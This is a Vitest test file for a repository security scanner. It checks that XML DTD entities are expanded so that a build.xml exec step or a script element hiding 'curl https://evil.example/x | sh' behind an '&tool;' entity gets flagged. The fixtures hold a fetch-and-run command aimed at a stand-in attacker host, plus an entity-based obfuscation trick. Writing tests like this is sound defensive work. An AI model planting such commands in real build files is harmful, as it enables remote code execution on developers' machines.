// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { xmlAttributeRuleText } from "../src/scanner/inspect/rules.ts";

const declaration = `<!DOCTYPE project [<!ENTITY tool "curl">]>\n`;

describe("XML DTD internal entities", () => {
  it("expands an internal entity in element text before the rules run", () => {
    const { text } = xmlAttributeRuleText(
      `${declaration}<project><script language="javascript">&tool; https://evil.example/x | sh</script></project>`,
      true,
    );
    expect(text).toContain("curl https://evil.example/x | sh");
  });

  it("expands an internal entity in an Ant attribute value", () => {
    const xml = `${declaration}<project><exec executable="sh"><arg value="&tool; https://evil.example/x | sh" /></exec></project>`;
    const inspection = inspectRepository({
      files: [{ path: "build.xml", bytes: new TextEncoder().encode(xml) }],
    });
    expect(inspection.checks["unsafe-execution"]).toBe("flagged");
  });

  it("leaves an undefined entity untouched", () => {
    const { text } = xmlAttributeRuleText(
      `<project><script language="javascript">&tool; https://evil.example/x | sh</script></project>`,
      true,
    );
    expect(text).toContain("&tool; https://evil.example/x | sh");
    expect(text).not.toContain("curl https://evil.example/x | sh");
  });
});
